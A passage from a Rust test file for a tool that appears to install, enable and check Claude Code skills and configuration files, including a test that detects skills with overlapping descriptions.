        origin: prowess_source::Origin::Local(file),
        skill: None,
        requested: prowess_source::Requested::Default,
    };
    let load = || new.engine.plan_setup(&spec, Path::new("")).unwrap();
    let before = tree(new.dir.path());
    let plan = load();
    assert_eq!(tree(new.dir.path()), before);
    assert_eq!(plan.skills.items.len(), 3);
    assert_eq!(plan.off, ["idle"]);
    assert_eq!(plan.instructions, [".claude/CLAUDE.md"]);
    assert!(plan.unset().contains("DOCS_TOKEN"));
    assert!(plan.left.is_empty(), "{:?}", plan.left);
    let failed = new.engine.apply_setup(plan, false).unwrap();
    assert!(failed.is_empty(), "{failed:?}");
    let home = |rel: &str| new.path("home").join(rel);
    assert!(home(".claude/skills/kept/SKILL.md").exists());
    assert!(!home(".claude/skills/idle").exists());
    let text = fs::read_to_string(home(".claude.json")).unwrap();
    assert!(text.contains("${DOCS_TOKEN}"), "{text}");
    let user = new.engine.user();
    assert_eq!(new.engine.sets(&user).unwrap().len(), 1);

    // The one that was off can be turned on, and nothing is left to do.
    let plan = new.engine.plan_enable(&user, &names, false).unwrap();
    plan.apply(&user, false).unwrap();
    assert!(home(".claude/skills/idle/SKILL.md").exists());
    let again = load();
    assert!(again.is_empty() && again.left.is_empty(), "{again:?}");
    assert_eq!(again.here, 6);

    // What is different here stays.
    fs::write(home(".claude/CLAUDE.md"), "Mine.").unwrap();
    let again = load();
    assert!(again.is_empty());
    assert_eq!(again.left.len(), 1);
}

#[test]
fn doctor_finds_skills_that_compete() {
    let world = World::new();
    let write = |name: &str, more: &str, text: &str| {
        let text = format!("---\nname: {name}\n{more}description: {text}\n---\nx");
        world.write(&format!("home/.claude/skills/{name}/SKILL.md"), &text);
    };
    world.write(
        "home/.vscode/extensions/anthropic.claude-code-1.0.0/package.json",
        "{}",
    );
    let about = "Writes release notes from the commits since the last tag";
    write("notes", "", about);
    write("release-notes", "", &format!("{about}, for a changelog"));
    write("by-hand", "disable-model-invocation: true\n", about);
    write(
        "pdf",
        "",
        "Extracts tables and images out of scanned PDF documents",
    );
    let checks = world.engine.doctor(&[world.engine.user()]);
    let found: Vec<_> = checks.iter().filter(|one| one.code == "alike").collect();
    assert_eq!(found.len(), 1, "{found:?}");
    assert!(found[0].message.starts_with("`notes` and `release-notes`"));
}
